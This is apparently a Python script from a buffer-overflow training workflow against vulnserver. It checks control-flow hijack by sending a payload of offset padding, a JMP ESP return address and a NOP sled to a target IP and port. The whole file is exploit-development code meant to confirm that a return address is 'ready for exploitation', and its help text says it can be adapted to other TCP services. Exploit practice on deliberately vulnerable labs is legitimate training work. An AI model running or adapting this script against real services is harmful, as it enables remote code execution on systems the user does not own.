import socket
import argparse
import sys

def print_help():
    print("""
EIP to ESP Jump Checker for Buffer Overflow Vulnerability Detection
---------------------------------------------------------------------

SYNOPSIS
    python3 jump.py [-i IP] [-p PORT] [-off OFFSET] [-jmp JMP_ESP_ADDRESS] [-h] [--help]
    python3 jump.py [--ip IP] [--port PORT] [--offset OFFSET] [--jmp-esp JMP_ESP_ADDRESS] [-h] [--help]

DESCRIPTION
    Designed to check jump capability from EIP to ESP in buffer overflow vulnerabilities by sending jmp_esp address to EIP.
    Use after overwrite check using overwrite.py - Ideal for testing vulnserver by Sorathiya Viral.    
    
    Tested with vulnserver only, but can be adapted for other TCP services by modifying the payload and response handling logic.

OPTIONS
    -i IP                   --ip IP                     Target IP address (REQUIRED)
    -p PORT                 --port PORT                 Target TCP port (REQUIRED) [1-65535]
    -off OFFSET             --offset OFFSET             Exact offset to EIP (REQUIRED)
    -jmp JMP_ESP_ADDRESS    --jmp-esp JMP_ESP_ADDRESS   JMP ESP address (little-endian, 4 bytes) (REQUIRED)

    -h                      --help                      Show this help message and exit

VALID ARGUMENTS
    IP          : valid IPv4 format (xxx.xxx.xxx.xxx)
    PORT        : 1-65535
    OFFSET      : 16-10000 (exact offset to EIP identified with findoff.py)
    JMP_ESP     : 8-character hex value of JMP ESP address (e.g., 745C14A7 for \xA7\x14\x5C\x74)

AUTHOR
    Sorathiya Viral - https://github.com/Sorathiya-Viral

VERSION
    1.0 (2026-02-07) - Added command-line options for IP, PORT, OFFSET, and JMP ESP address to make the script more flexible and reusable.
    """)
    sys.exit(0)


def validate_args(ip, port, offset, jmp_esp):
    """
    Standalone argument validator - returns True/False only.
    Note: This is a basic validation and can be enhanced with more robust checks
    """
    # IP validation (basic IPv4 format check)
    ip_parts = ip.strip().split('.')
    if len(ip_parts) != 4:
        return False
    for part in ip_parts:
        if not part.isdigit():
            return False
        num = int(part)
        if num < 0 or num > 255:
            return False
    
    # Port validation
    if not isinstance(port, int) or not (1 <= port <= 65535):
        return False
    
    # Length validations
    if not isinstance(offset, int) or offset < 16 or offset > 10000:
        return False
    
    # JMP ESP value validation (if provided)
    if jmp_esp is not None:
        if not isinstance(jmp_esp, str) or len(jmp_esp) != 8:
            return False
        try:
            int(jmp_esp, 16)  # Check if it's a valid hex string
        except ValueError:
            return False
    
    return True


def main(TARGET_IP, TARGET_PORT, offset, JMP_ESP):

    if not validate_args(TARGET_IP, TARGET_PORT, offset, JMP_ESP):
        print("\n[!] Invalid arguments provided. Please check the help manual for correct usage.\n")
        sys.exit(1)
  
    JMP_ESP = bytes.fromhex(JMP_ESP)  # Convert hex string to bytes
    padding = b"A" * offset
    marker  = b"\x90" * 16 + b"BBBBCCCCDDDD"
    payload = padding + JMP_ESP + marker

    print(payload)

    s = None
    try:
        print(f"[*] Sending {len(payload)} bytes to test JMP ESP...")
        s = socket.socket()
        s.settimeout(0.5)
        s.connect((TARGET_IP, TARGET_PORT))
        s.sendall(payload)
        
        print(f"\n[+] Payload sent : EIP value should be 0x{JMP_ESP}.")
        print("   [+] ESP value should be NOP 0x90 region or fixed pattern.")
        print("   [+] If yes, JMP_ESP is correct and ready for exploitation.")
        print("   [!] If not, pick another JMP_ESP and try again.")
        
        return True
    except Exception as e:
        print(f"\n[!] Connection error : {e}")
        return False
    finally:
        if s:
            try:
                s.close()
            except:
                pass


if __name__ == "__main__":

    for arg in sys.argv[1:]:
        if arg in ['-h', '--help']:
            print_help()

    # Check for no args or help flag first
    if len(sys.argv) == 1:
        print("\n[!] No arguments provided. Use -h or --help for usage information.\n")

    parser = argparse.ArgumentParser(
        add_help=False,
        description='EIP to ESP jump checker for vulnserver to confirm that we can jump to ESP from EIP.'
    )

    parser.add_argument('-i', '--ip', type=str, required=True, help='Target IP')
    parser.add_argument('-p', '--port', type=int, required=True, help='Target Port')
    parser.add_argument('-off', '--offset', type=int, required=True, help='Exact offset to EIP')
    parser.add_argument('-jmp', '--jmp-esp', type=str, required=True, help='JMP ESP address (little-endian, 4 bytes)')

    try:
        args = parser.parse_args()
        main(args.ip, args.port, args.offset, args.jmp_esp)
    except SystemExit:
        print("\n[!] Something is wrong with the arguments provided .... Use following Help Manual for correct usage.\n")
        print_help()
